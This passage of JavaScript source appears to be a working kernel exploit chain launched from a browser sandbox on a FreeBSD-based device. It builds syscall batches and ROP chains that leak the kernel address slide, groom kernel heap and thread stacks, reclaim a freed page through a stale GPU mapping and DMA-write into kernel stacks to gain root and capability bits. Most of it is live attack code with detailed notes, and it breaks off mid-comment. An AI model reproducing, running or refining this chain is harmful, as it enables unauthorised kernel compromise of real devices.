          lsk.forward = [{ to: lre, arg: 0 }, { to: lbi, arg: 0 }, { to: lli, arg: 0 }];
          pre.push(lsk, lre, lbi, lli);
          if (IMO_STUFF_STEP >= 2) {
            const csk = sc(SYSCALL.socket, [2, 1 | 0x20000000, 0]);                      // AF_INET, SOCK_STREAM|SOCK_NONBLOCK (conn)
            const csn = sc(SYSCALL.setsockopt, [0, 0xffff, 0x1001, bufsz, 4]);           // SO_SNDBUF
            const cco = sc(SYSCALL.connect, [0, sa, 16]);                                // non-block => EINPROGRESS
            csk.forward = [{ to: csn, arg: 0 }, { to: cco, arg: 0 }];
            pre.push(csk, csn, cco);
            if (IMO_STUFF_STEP >= 3) pre.push(sc(SYSCALL.nanosleep, [ts, 0]));
            if (IMO_STUFF_STEP >= 4) {
              const acc = sc(SYSCALL.accept, [0, 0, 0]);                                 // non-block accept
              const arc = sc(SYSCALL.setsockopt, [0, 0xffff, 0x1002, bufsz, 4]);         // SO_RCVBUF on acceptfd
              acc.forward = [{ to: arc, arg: 0 }];
              lsk.forward.push({ to: acc, arg: 0 });
              pre.push(acc, arc);
              if (IMO_STUFF_STEP >= 6) {
                // SOCK_NONBLOCK at creation is NOT honored here (write hung), so FORCE non-blocking via FIONBIO; then the
                // write returns EWOULDBLOCK after filling the buffer instead of waiting for the never-reading peer.
                // 'wrote' = bytes actually queued = the effective (RLIMIT_SBSIZE-clamped) buffer capacity per socket.
                const cfl = sc(SYSCALL.fcntl, [0, 4, 4]);                                    // F_SETFL O_NONBLOCK (standard non-block)
                const cnb = sc(SYSCALL.ioctl, [0, 0x8004667e, one]);                        // FIONBIO=1 (belt + suspenders)
                const wr = sc(SYSCALL.write, [0, IMO_STUFF_SRC, 0x500000]);                  // 5MB: with RLIMIT_SBSIZE unclamped + SO_SNDBUF=6MB this should now fit in one write
                csk.forward.push({ to: cfl, arg: 0 }, { to: cnb, arg: 0 }, { to: wr, arg: 0 });
                pre.push(cfl, cnb, wr);
              }
            }
          }
        }
      }
    }
    const sopts = [];
    for (let i = 0; i < IMO_NJOIN; i++) {
      const m = malloc(8);
      write32(m, ((i + 1) << 24 | 0x0101ef) >>> 0);   // imr_multiaddr = 239.1.1.(i+1), network byte order
      write32(m + 4, 0);                                // imr_interface = INADDR_ANY
      sopts.push(sc(SYSCALL.setsockopt, [0, 0, 12, m, 8]));   // fd (arg0) via forward, IPPROTO_IP=0, IP_ADD_MEMBERSHIP=12
    }
    const sock = sc(SYSCALL.socket, [2, 2, 0]);   // AF_INET=2, SOCK_DGRAM=2
    sock.forward = sopts.map((s) => ({ to: s, arg: 0 }));
    IMO_READ_BASE = 1 + pre.length;               // getpid=call0; groom=calls 1..pre.length; join socket=call(1+pre.length)
    return pre.concat([sock]).concat(sopts);
  }

  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const ibd = malloc(16); write32(ibd + 0x0, 0xc0023f00); write64(ibd + 0x4, CMD); write32(ibd + 0xc, 7);
  const arg = malloc(16); write32(arg + 0x0, 0); write32(arg + 0x4, 1); write64(arg + 0x8, BigInt(ibd));
  const ibw = malloc(16); write32(ibw + 0x0, 0xc0023f00); write64(ibw + 0x4, CMDW); write32(ibw + 0xc, 7);
  const argw = malloc(16); write32(argw + 0x0, 0); write32(argw + 0x4, 1); write64(argw + 0x8, BigInt(ibw));
  const ibw2 = malloc(16); write32(ibw2 + 0x0, 0xc0023f00); write64(ibw2 + 0x4, CMDW2); write32(ibw2 + 0xc, 7);
  const argw2 = malloc(16); write32(argw2 + 0x0, 0); write32(argw2 + 0x4, 1); write64(argw2 + 0x8, BigInt(ibw2));
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());

  const c = [];
  // small GPU buffers (CMD only needs the IB; mapped SZ-sized for simplicity, well-separated)
  c.push(sc(SYSCALL.mmap, [CMD, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DST, SZ, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [DIAG2, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  // TSBUF timespec: post-wake resume dwell (TERMTEST) AND the post-spray settle (all paths need parked kstacks).
  c.push(sc(SYSCALL.mmap, [TSBUF, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
  c.push(sc(SYSCALL.mmap, [RTREPLY, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));  // every load (F12 slide + heap groom)
  if (SC587_PROBE) {   // standalone sc636 (no fire): reachable through the sandbox? baseline ret should be 1 (EPERM, cap62 clear)
    c.push(sc(SYSCALL.cap62_oracle, [0, 0], { store_abs: [DIAG + 0x800n] }));  // sc636(0,0) ret -> DIAG+0x800 (open clobbers DIAG)
  }
  // ROOT PROOF: baseline getuid BEFORE the fire (expect the non-zero WebProcess sandbox uid) -> DIAG+0x810
  if (TERMTEST && DOFIRE) c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x810n] }));
  // SEED proof-slot sentinels in BATCH1 (always runs). BATCH2 (CLEAN only) overwrites with the real getuid/cap62.
  // On a gate=MISS, BATCH2 is skipped => the sentinel SURVIVES => we can tell a MISS apart from a real zero
  // (DIAG is MAP_ANON/fresh-zeroed each load, so without this a MISS reads 0 == a false "root/cap62-set").
  if (TERMTEST && DOFIRE) { c.push(st(DIAG + 0x808n, 0x11111111n)); c.push(st(DIAG + 0x818n, 0x22222222n)); }
  if (WRITEPATH || FIRE || TERMTEST || FLOODREAD || PCBWRITE) {   // GPU-write source (WBUF) + packet buffer (CMDW) [+FLOODREAD]
    c.push(sc(SYSCALL.mmap, [WBUF, 0x4000, PROT_RW | GPU_R, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    c.push(sc(SYSCALL.mmap, [CMDW2, 0x4000, PROT_RW | GPU_R | GPU_W, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));
    if (FLOODREAD) c.push(sc(SYSCALL.mmap, [RDBUF, 0x4000, PROT_RW, MAP_ANON | MAP_PRIVATE | MAP_FIXED, -1, 0]));  // copyout landing (CPU-readable)
    if (WRITEPATH) c.push(st(WBUF, WSENT));          // DMA-WRITE source sentinel (sentinel-write path only)
  }
  c.push(sc(SYSCALL.open, [(() => { const d = malloc(16); write_string(d, '/dev/null'); return d; })(), 0, 0], { store_abs: [DIAG] }));

  // F12 slide leak, run EVERY load: gives the deterministic slide AND its socket/write/recvfrom allocs groom
  // the kernel heap before the spray (the leak pass's ~40% clean vs the fire's ~0% traced to this difference).
  {
    const dF = RTM_HDR_F, gF = dF + 0x10, auF = gF + 0x100, msglenF = auF + 0x100;
    const msgF = malloc(msglenF);
    for (let i = 0; i < msglenF; i += 8) write64(msgF + i, 0n);
    write8(msgF + 0x00, msglenF & 0xff); write8(msgF + 0x01, (msglenF >> 8) & 0xff); write8(msgF + 0x02, RTM_VERSION); write8(msgF + 0x03, RTM_GET);
    write32(msgF + 0x0c, RTA_DST_F | RTA_GENMASK_F | RTA_AUTHOR_F); write32(msgF + 0x14, 0x13371337);
    write8(msgF + dF, 0x10); write8(msgF + dF + 1, AF_INET_F); write32(msgF + dF + 4, 0x0100007f);  // DST=127.0.0.1
    write8(msgF + gF, 0xff); write8(msgF + auF, 0xff); write8(msgF + auF + 1, AF_INET6_F);           // AUTHOR len=0xff => over-read
    const oneF = malloc(4); write32(oneF, 1);
    const tsF = malloc(0x10); write64(tsF, 0n); write64(tsF + 8, 2000000n);
    const fsockF = sc(SYSCALL.socket, [AF_ROUTE, SOCK_RAW_L, 0]);
    const foptF = sc(SYSCALL.setsockopt, [0, SOL_SOCKET_F, SO_USELOOPBACK, oneF, 4]);
    const fwrF = sc(SYSCALL.write, [0, msgF, msglenF]);
    const fnapF = sc(SYSCALL.nanosleep, [tsF, 0]);
    const frdF = sc(SYS_RECVFROM, [0, RTREPLY, 0x800, MSG_DONTWAIT_F, 0, 0]);
    fsockF.forward = [{ to: foptF, arg: 0 }, { to: fwrF, arg: 0 }, { to: frdF, arg: 0 }];
    c.push(fsockF, foptF, fwrF, fnapF, frdF);
  }

  // CRED DRAIN (CREDGROOM): CRED_DRAIN held AF_INET6 sockets, each carrying a 392-byte IPV6_RTHDR sticky option
  // (M_IP6OPT, 512 bucket), empty the 512-zone per-CPU cache so the post-free setuid's malloc(360) is forced into
  // keg_fetch_slab => a FRESH 16KB slab carved from our just-freed frame. Sockets stay open (held) => no churn.
  if (CREDGROOM) {
    // PIN to one WebProcess-allowed core (11, in cpuset {9,11,13,14,15}) so the drain + the post-free setuid
    // share ONE per-CPU 512 cache => the setuid's malloc(360) hits the drained (empty) cache => fresh slab.
    { const pm = malloc(16); write64(pm, 1n << 11n); write64(pm + 8, 0n);
      c.push(sc(SYSCALL.cpuset_setaffinity, [3, 1, -1, 16, pm], { store_abs: [DIAG + 0x830n] })); }
    const rbuf = malloc(392);
    for (let o = 0; o < 392; o += 8) write64(rbuf + o, 0n);
    write8(rbuf + 1, 0x30);   // ip6r0_len = 48 (type-0 rthdr length in 8-byte units - 1 region = 2*segleft)
    write8(rbuf + 2, 0x00);   // ip6r0_type = 0 (routing header type 0)
    write8(rbuf + 3, 0x18);   // ip6r0_segleft = 24 => total = 8 + 16*24 = 392 bytes
    for (let i = 0; i < CRED_DRAIN; i++) {
      const sopt = sc(SYSCALL.setsockopt, [0, 41, 51, rbuf, 392]);   // IPPROTO_IPV6=41, IPV6_RTHDR=51
      const so = sc(SYSCALL.socket, [28, 2, 0], { forward: [{ to: sopt, arg: 0 }] });  // AF_INET6=28, SOCK_DGRAM=2
      c.push(so, sopt);
    }
  }
  // PIPE DRAIN + PIN (PIPEGROOM): pin core 11, then empty the pipe-zone per-CPU cache so the post-free spray's
  // pipe() allocs are forced into fresh slabs (container-0 page grabs) that can carve our just-freed frame.
  if (PIPEGROOM) {
    { const pm = malloc(16); write64(pm, 1n << 11n); write64(pm + 8, 0n);
      c.push(sc(SYSCALL.cpuset_setaffinity, [3, 1, -1, 16, pm], { store_abs: [DIAG + 0x830n] })); }
    for (let i = 0; i < PIPE_DRAIN; i++) c.push(sc(SYSCALL.pipe, []));
  }
  // stale-PTE setup over 64 pages
  const ftrunc1 = sc(SYSCALL.ftruncate, [0, SZ]);
  const fillmap = sc(SYSCALL.mmap, [FILL, SZ, PROT_RW, MAP_SHARED | MAP_FIXED, 0, 0]);
  const victim  = sc(SYSCALL.mmap, [P, SZ, 0x1 | GPU_R | (VGPUW ? GPU_W : 0), MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const victim2 = sc(SYSCALL.mmap, [VICTIM2, SZ, 0x1 | GPU_R | GPU_W, MAP_PRIVATE | MAP_FIXED, 0, 0]);
  const ftrunc0 = sc(SYSCALL.ftruncate, [0, 0]);
  const closefd = sc(SYSCALL.close, [0]);
  const shmfwd = [{ to: ftrunc1, arg: 0 }, { to: fillmap, arg: 4 }, { to: victim, arg: 4 }];
  if (DUALMAP) shmfwd.push({ to: victim2, arg: 4 });
  shmfwd.push({ to: ftrunc0, arg: 0 }, { to: closefd, arg: 0 });
  c.push(sc(SYS_SHM_OPEN, [SHM_ANON, O_RDWR, 0], { forward: shmfwd }));
  c.push(ftrunc1); c.push(fillmap);
  // Per-page PAT sentinel (16 pages): disambiguates GPU-read-works-but-no-reclaim (PAT) from
  // GPU-not-reading (ZERO) from file-slab reclaim (kernel pointers).
  for (let o = 0n; o < BigInt(SZ); o += 0x1000n) c.push(st(FILL + o, PAT));
  /*KSTACKSENTINEL*/
  c.push(victim);
  c.push(sc(SYS_MLOCK, [P, SZ]));
  c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | (VGPUW ? GPU_W : 0)]));   // COW -> stale GPU PTE on all pages
  if (DUALMAP) {   // 2nd mapping established AFTER P so the page is already pool-0; its PTE is GPU_W
    c.push(victim2);
    c.push(sc(SYS_MLOCK, [VICTIM2, SZ]));
    c.push(sc(SYSCALL.mprotect, [VICTIM2, SZ, PROT_RW | GPU_R | GPU_W]));   // COW -> stale GPU_W PTE (write side)
  }
  // === PER-PIPE POOL (ReclaimLanding fix): pipe_read holds an exclusive per-pipe I/O lock (pp+0x228) across the
  // data-wait, so N readers on ONE pipe => only 1 sleeps in piperd(0x104c); the rest park in the lock acquire
  // (no 0x104c frame) => ~1/N locate coverage. Give EACH reader its OWN pipe => every reclaimed kstack carries the
  // pri=0x104c+cpipe signature. Create the pipes BEFORE the free (their 16KB buffers must NOT carve P's freed pages);
  // the reader-threads are sprayed AFTER the free (below, where the old shared spray was).
  const PP_N = PCBLAND ? 64 : 0;
  const ppTp = [];
  if (PP_N) {
    const tt = native_context.targets;
    for (let p = 0; p < PP_N; p++) {
      const parkp = malloc(0x400);
      for (let a = parkp + 0x40; a < parkp + 0x200; a += 8) write64(a, BigInt(tt.ret));   // ret-sled
      let kk = parkp + 0x200;
      const pu = (v) => { write64(kk, v); kk += 8; };
      pu(BigInt(tt.pop_rdi)); pu(BigInt(PIPEFD));                       // rfd (store_abs overwrites @parkp+0x208)
      pu(BigInt(tt.pop_rax)); pu(BigInt(SYSCALL.read));
      pu(BigInt(tt.pop_rsi)); pu(BigInt(FLOODREAD ? Number(RDBUF) : parkp + 0x340));
      pu(BigInt(tt.pop_rdx)); pu(FLOODREAD ? 0x40n : 0x100n);
      pu(BigInt(tt.syscall_wrapper));
      pu(BigInt(tt.pop_rdi)); pu(0n);                                  // re-park forever if read returns
      pu(BigInt(tt.pop_rax)); pu(BigInt(SYSCALL.select));
      pu(BigInt(tt.pop_rsi)); pu(0n);
      pu(BigInt(tt.pop_rdx)); pu(0n);
      pu(BigInt(tt.pop_rcx)); pu(0n);
      pu(BigInt(tt.pop_r8));  pu(0n);
      pu(BigInt(tt.syscall_wrapper));
      const tpp = malloc(0x68);
      for (let o = 0; o < 0x68; o += 8) write64(tpp + o, 0n);
      write64(tpp + 0x00, BigInt(tt.ret));
      write64(tpp + 0x10, BigInt(parkp));
      write64(tpp + 0x18, 0x80n);
      write64(tpp + 0x20, BigInt(parkp));
      write64(tpp + 0x28, 0x400n);
      ppTp.push(tpp);
      c.push(sc(SYSCALL.pipe, [], { store_abs: p === 0 ? [RFD, BigInt(parkp) + 0x208n] : [BigInt(parkp) + 0x208n] }));  // pipe BEFORE free
    }
    // KSTACK-CACHE DRAIN (ReclaimWinner+KstackVsPage): vm_thread_new POPS the kstack_cache (cap=128) before any
    // fresh vm_page_grab; 64 pool threads (<128) ALL reuse cached stacks => zero fresh pages => can never tile the
    // ftrunc0-freed 0x4000 page P (kstack_pages=1 => one 0x4000 page/stack == P). Spray DRAIN_N>128 cheap
    // shared-chain select-park throwaways PRE-free to EMPTY the cache => post-free pool pipe_read threads do fresh
    // pool-0 imports => one lands on P carrying pri=0x104c+cpipe. Drains block forever (never refill the cache).
    const DRAIN_N = 160;
    const dpark = malloc(0x400);
    for (let a = dpark + 0x40; a < dpark + 0x200; a += 8) write64(a, BigInt(tt.ret));   // ret-sled
    let dk = dpark + 0x200; const dpu = (v) => { write64(dk, v); dk += 8; };
    dpu(BigInt(tt.pop_rdi)); dpu(0n);           // select(0,NULL,NULL,NULL,NULL) => block forever, never exits
    dpu(BigInt(tt.pop_rax)); dpu(BigInt(SYSCALL.select));
    dpu(BigInt(tt.pop_rsi)); dpu(0n);
    dpu(BigInt(tt.pop_rdx)); dpu(0n);
    dpu(BigInt(tt.pop_rcx)); dpu(0n);
    dpu(BigInt(tt.pop_r8));  dpu(0n);
    dpu(BigInt(tt.syscall_wrapper));
    const dtp = malloc(0x68);
    for (let o = 0; o < 0x68; o += 8) write64(dtp + o, 0n);
    write64(dtp + 0x00, BigInt(tt.ret));
    write64(dtp + 0x10, BigInt(dpark));
    write64(dtp + 0x18, 0x80n);
    write64(dtp + 0x20, BigInt(dpark));
    write64(dtp + 0x28, 0x400n);
    for (let i = 0; i < DRAIN_N; i++) c.push(sc(SYSCALL.thr_new, [dtp, 0x68]));   // PRE-free: empties kstack_cache
  }
  c.push(ftrunc0);                                          // free the shm page(s) -> order-0 LIFO freelist HEAD
  // RECLAIM-FIRST (ReclaimRace): the just-freed page is inserted at the order-0 LIFO freelist HEAD
  // (vm_page free sink 0x80db3860 -> buddy insert pmap_page_link_into_bucket 0x8081dc90: a lone page whose buddy is
  // in-use does NOT coalesce; it links at bucket head). The NEXT order-0 grab ANYWHERE in the system pops that head
  // (vm_thread_new 0x80743450 -> vm_page_grab 0x80db7990 -> vm_page_alloc_container_pindex 0x80db4a40, kstack_pages=1,
  // one 0x4000 page). The kstack_cache is already drained (cnt 0x837c9dd0 > cap 0x81d11d40 => exits DISPOSE not refill),
  // so our pool thr_new do FRESH grabs. They MUST be the first grab: spray them here with ZERO intervening syscalls,
  // before munmap/closefd (and the scheduler yields they take) let a kern_select bg thread pop the head first.
  if (PCBLAND) for (let p = 0; p < ppTp.length; p++) c.push(sc(SYSCALL.thr_new, [ppTp[p], 0x68], p === 0 ? { store_abs: [DIAG2] } : undefined));   // per-pipe pool reader kstacks grab P FIRST
  // cleanup AFTER we won the page (insurance; object sub-2MB so likely already buddy): drop fd + FILL shared mapping.
  // do NOT munmap wired victim P: vm_map_unwire_range calls gbase_gvmsw_unmap -> would tear stale PTE.
  c.push(sc(SYSCALL.munmap, [FILL, SZ]));
  c.push(closefd);
  // CRED RECLAIM (CREDGROOM): single setuid(getuid()) immediately after the free => crcopysafe malloc(360) lands on
  // the freed frame (512 cache drained above). getuid's rax (our real uid) forwards into setuid's arg[0] (self-setuid,
  // POSIX-unprivileged). uid recorded @DIAG+0x820 for the scan; setuid rc @DIAG+0x828.
  if (CREDGROOM) {
    c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x820n] }));           // our real uid -> scan predicate
    const suid = sc(SYSCALL.setuid, [0], { store_abs: [DIAG + 0x828n] });
    const guid = sc(SYSCALL.getuid, [], { forward: [{ to: suid, arg: 0 }] }); // rax(uid) -> setuid arg0
    c.push(guid, suid);
  }
  // PIPE RECLAIM (PIPEGROOM): spray pipe()s right after the free => fresh pipe-zone slabs carve from the freed frame.
  // Each pipe() allocs a pipepair (zone, ~25/16KB slab) + a 16KB buffer. We want the STRUCT slab on the frame.
  if (PIPEGROOM) {
    for (let i = 0; i < PIPE_SPRAY; i++) c.push(sc(SYSCALL.pipe, []));
  }

  // KSTACK RECLAIM: spray thr_new (0x1c7). Each new thread's kernel stack is allocated by
  // vm_thread_new -> vm_page_grab(container-0 kstack obj, pool 0) == the SAME pool-0 signature that
  // MAP_SHARED anon (QAT) reclaimed. Threads park ALIVE across the GPU read; their kstacks hold saved
  // kernel return addresses (KASLR) + ucred/trapframe pointers. rtp=0 skips all priv checks.
  // Park = BLOCKING select(0,NULL,NULL,NULL,NULL) (0x5d): thread blocks forever in-kernel, NO CPU spin,
  // NO fault, kstack holds the select syscall frame (kernel return addrs). Child ROP chain at park+0x80
  // (shared, read-only). rdi=arg=0 (nfds=0); set rax/rsi/rdx/rcx/r8=0 (NULL sets + NULL timeout).
  // RET-SLED park: tf_rsp lands near stack_base+stack_size with unknown kernel alignment/-8, so fill a
  // wide region with t.ret; wherever RSP lands it slides UP to the select chain at park+0x200.
  // pipe-wake setup is FIRE-ONLY. Recon parks block forever (no wake needed), so it avoids the pipe/dup2
  // and the pipe-select chain entirely => identical to the proven known-good recon park.
  if ((FIRE || PIPEPARK || TERMTEST) && !CREDGROOM && !PIPEGROOM && !SKIP_PIPE) {   // CREDGROOM/PIPEGROOM: skip the park-pipe (competes / is the groom itself)
    // old pipe() (0x2a) returns rfd(rax)/wfd(rdx). NO dup2: dup2(rfd,100)=EBADF (sandbox rejects high fds),
    // which corrupts the shared park. Park threads select directly on rfd (= PIPEFD, observed stable at 8);
    // store_abs rfd->RFD so the wake writes wfd(=rfd+1) to wake all parked threads.
    c.push(sc(SYSCALL.pipe, [], { store_abs: [RFD] }));
  }

  const t2 = native_context.targets;
  const park = malloc(0x400);
  for (let a = park + 0x40; a < park + 0x200; a += 8) write64(a, BigInt(t2.ret));  // ret-sled
  let k = park + 0x200;
  const push = (v) => { write64(k, v); k += 8; };
  if (PCBLAND) {
    // FloodWrite Phase-1 park: block in pipe_read on the empty pipe (writer open) => thread sleeps in pipe_read,
    // cpu_switch spills rbx=rpipe into pcb+0x30 on this thread's own kstack. The kstack (+PCB) flood-lands; we
    // GPU-read + match the PCB signature. READ-ONLY: no wake, no GPU-write, no fire.
    const rdbuf = FLOODREAD ? Number(RDBUF) : park + 0x340;          // FLOODREAD: land copyout in fixed RDBUF (JS-readable in poc_main)
    push(BigInt(t2.pop_rdi)); push(BigInt(PIPEFD));                   // rfd (empty pipe, writer open => read() blocks in pipe_read)
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.read));
    push(BigInt(t2.pop_rsi)); push(BigInt(rdbuf));                    // buf (RDBUF under FLOODREAD)
    push(BigInt(t2.pop_rdx)); push(FLOODREAD ? 0x40n : 0x100n);      // len = 0x40 == planted cnt => single copyout, clean exit
    push(BigInt(t2.syscall_wrapper));
    push(BigInt(t2.pop_rdi)); push(0n);                              // re-park forever if read ever returns
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(0n);
    push(BigInt(t2.pop_rdx)); push(0n);
    push(BigInt(t2.pop_rcx)); push(0n);
    push(BigInt(t2.pop_r8));  push(0n);
    push(BigInt(t2.syscall_wrapper));
  } else if (FIRE || PIPEPARK || TERMTEST) {
    // PIPE-WAKE park: select(PIPEFD+1, &readset{PIPEFD}, 0,0, NULL) blocks until PIPEFD readable.
    // The wake write()s the pipe => all parked threads' select() returns. The hijacked one runs its ROP; the
    // others RE-PARK via select(0,NULL..) (block forever) instead of thr_exit. WakeReclaimHazard: mass thr_exit =>
    // 127 kstack-dispose => 127 all-core TLB-shootdown rendezvous; an imperfect-resume IF-off core can't ACK => freeze.
    // Re-parking removes the storm entirely, so even an imperfect resume degrades to one hung thread, not a hard-lock.
    const readset = park + 0x320;
    for (let o = 0; o < 128; o += 8) write64(readset + o, 0n);
    write64(readset + (PIPEFD >> 6) * 8, 1n << BigInt(PIPEFD & 63));   // set the PIPEFD bit
    push(BigInt(t2.pop_rdi)); push(BigInt(PIPEFD + 1));                // nfds
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(BigInt(readset));                  // &readset
    push(BigInt(t2.pop_rdx)); push(0n);
    push(BigInt(t2.pop_rcx)); push(0n);
    push(BigInt(t2.pop_r8));  push(0n);                               // NULL timeout
    push(BigInt(t2.syscall_wrapper));
    push(BigInt(t2.pop_rdi)); push(0n);                              // post-wake RE-PARK: select(0,NULL,NULL,NULL,NULL)
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));          // blocks forever => thread stays alive, NEVER exits
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  } else {
    // KNOWN-GOOD recon park: select(0, NULL, NULL, NULL, NULL) blocks in-kernel forever (no callout, no
    // readset, no wake) => kstack holds the select frame for the GPU-read. Proven reclaim path.
    push(BigInt(t2.pop_rdi)); push(0n);                              // nfds=0
    push(BigInt(t2.pop_rax)); push(BigInt(SYSCALL.select));
    push(BigInt(t2.pop_rsi)); push(0n);                             // readfds=NULL
    push(BigInt(t2.pop_rdx)); push(0n);                             // writefds=NULL
    push(BigInt(t2.pop_rcx)); push(0n);                             // exceptfds=NULL
    push(BigInt(t2.pop_r8));  push(0n);                             // timeout=NULL
    push(BigInt(t2.syscall_wrapper));
  }
  const tp = malloc(0x68);
  for (let o = 0; o < 0x68; o += 8) write64(tp + o, 0n);
  write64(tp + 0x00, BigInt(t2.ret));              // start_func = ret -> slides the sled to the chain
  write64(tp + 0x10, BigInt(park));                // stack_base
  write64(tp + 0x18, 0x80n);                       // stack_size => RSP ~ park+0x80 (in the sled)
  write64(tp + 0x20, BigInt(park));                // tls_base -> mapped page (avoid %fs=0 fault)
  write64(tp + 0x28, 0x400n);                      // tls_size
  // OOM FIX (PCBLANDOOMFix 2026-12-16): PCBLAND skips the FIRE-gated pipe create (~line 322), so the park's
  // read(PIPEFD=9) blocks on an un-owned WebProcess IPC socket => mass blocking-read starves WebKit IPC => the
  // UIProcess kills the WebProcess ("not enough free system memory", N-invariant). Create an OWNED empty pipe
  // (read blocks in pipe_read => rbx=rpipe spills to PCB) and store_abs rfd into RFD (diag) AND the park chain's
  // PIPEFD immediate (park+0x208, the pop_rdi value slot) so every child reads OUR fd. Must precede the thr_new spray.
  // (PCBLAND pipe moved BEFORE the free into the per-pipe pool above; PCBLAND pool thr_new moved to IMMEDIATELY
  //  after ftrunc0 — RECLAIM-FIRST — so the pool is the first order-0 consumer of the freed LIFO head.)
  // arg(0x08)=0 => rdi=0=nfds; rtp(0x48)=0 skips priv; child/parent_tid=0 (no writeback)
  if (!CREDGROOM && !PIPEGROOM && !SKIP_THRNEW && !PCBLAND) for (let i = 0; i < RECLAIM; i++) c.push(sc(SYSCALL.thr_new, [tp, 0x68], i === 0 ? { store_abs: [DIAG2] } : undefined));

  // SETTLE (stability, ALL paths): thr_new RETURNS as soon as the thread is created, but the thread must then be
  // SCHEDULED, run its start_func, and BLOCK in select() before its kstack holds the stable select frame we read/hijack.
  // Without this dwell the GPU read/write races a thread still mid-entry => non-ptr/partial frame => recon MISS or ~1/3
  // fire panic. Sleep lets all 128 park. (Proven need: recon without it hit RECLAIMED_NONPTR / DMA_WRITE_MISS.)
  {
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, PCBLAND ? 300000000n : 100000000n));    // PCBLAND: 300ms to let the hot cpu_switch-PCB cache lines evict to RAM (GPU non-snooping). 100ms otherwise.
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));
  }

  // ESCAPE: now the page is freed + kstack-reclaimed. Flip GPU_W into the (already CPU-writable,
  // already GPU-wired) entry via a SEPARATE mprotect => routes to gbase_gvmsw_set_attr (attr-only):
  // no re-wire, no gvmsw remap, stale phys preserved => the stale GPU PTE becomes WRITABLE onto the kstack.
  if (LATEGPUW && (WRITEPATH || FIRE || (TERMTEST && DOFIRE) || PCBWRITE || FLOODREAD)) c.push(sc(SYSCALL.mprotect, [P, SZ, PROT_RW | GPU_R | GPU_W]));  // attr-only => writable stale PTE. PCBWRITE/FLOODREAD flip GPU_W; the write runs in BATCH2 (poc_run2) a full pass later (set_attr needs a pass to propagate).

  // Phase 4a: GPU-DMA-WRITE sentinel into the reclaimed kstack (src=WBUF, dst=P+WOFF), then
  // GPU-DMA-READ P->DST to confirm. One gc fd forwarded to both ioctls; CMD reused (batch is ordered).
  const iocw = sc(SYSCALL.ioctl, [0, 0xc0108102, argw]);   // write submit 1 (CMDW) - clean-resume ENTRY pivot
  const iocw2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argw2]); // write submit 2 (CMDW2) - clean-resume C body
  const ioc  = sc(SYSCALL.ioctl, [0, 0xc0108102, arg]);    // read submit (CMD)
  const fwd = (TERMTEST && DOFIRE) ? [{ to: ioc, arg: 0 }]   // PLANT-GATE SPLIT: BATCH1 read only; plant moves to BATCH2 CLEAN path
            : WRITEPATH ? [{ to: iocw, arg: 0 }, { to: ioc, arg: 0 }]   // WRITEPATH sentinel write + read (fd bug fix: forward BOTH; TERMTEST no longer swallows WRITEPATH)
            : [{ to: ioc, arg: 0 }];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: fwd }));
  if (TERMTEST && DOFIRE) {
    // CLEAN RESUME (CleanResume RE, verified 14.22): cap-62 RMW in scratch C (=S-0x400), then resume into
    // the kernel's own _sleep teardown at [S+0x80]=0x80e4710c (does mtx_unlock_spin + spinlock_exit popfq =>
    // releases the tdq mutex AND restores IF). Our chain touches NO lock/critnest/IF; no spin; process lives.
    // Two DMA writes (skip [S..S+0x28], which hold cpu_switch-RA/rbx/r14/TD/rbp and must stay intact):
    //   (1) ENTRY PIVOT -> [S+0x30..0x60]: rsp-relative down-pivot into C (no baked kstack VA).
    //   (2) C BODY -> [C..C+0xB8]: G0->TD, cap-62 RMW, set rbp=S+0x78 + eax=0, resume at 0x80e4710c.
    // [S+0x50/58] clobbered (saved rbx/r12 - don't-care); [S+0x60..0x78] PRISTINE (saved r13/r14/r15/rbp);
    // [S+0x80..] untouched. RESUME FIX 2026-12-16: the OLD entry clobbered the WHOLE [S+0x50..0x78] and
    // force-resumed straight to [S+0x80], SKIPPING sleepq_catch_signals' epilogue (0x80e473bd) that restores
    // r13/r14/r15. The select caller 0x8094c69d then did `mov rax,[r13+0x08]` on a garbage r13 => HARD-LOCK
    // (confirmed: every reclaim-HIT fire hung; every MISS survived). Fix: a 6-cell entry that touches only
    // [S+0x50]/[0x58] (rbx is re-restored by the wrapper's own epilogue; no reachable caller needs r12), and
    // a BODY tail that bounces through the REAL epilogue so the kernel restores r13/r14/r15 from the pristine
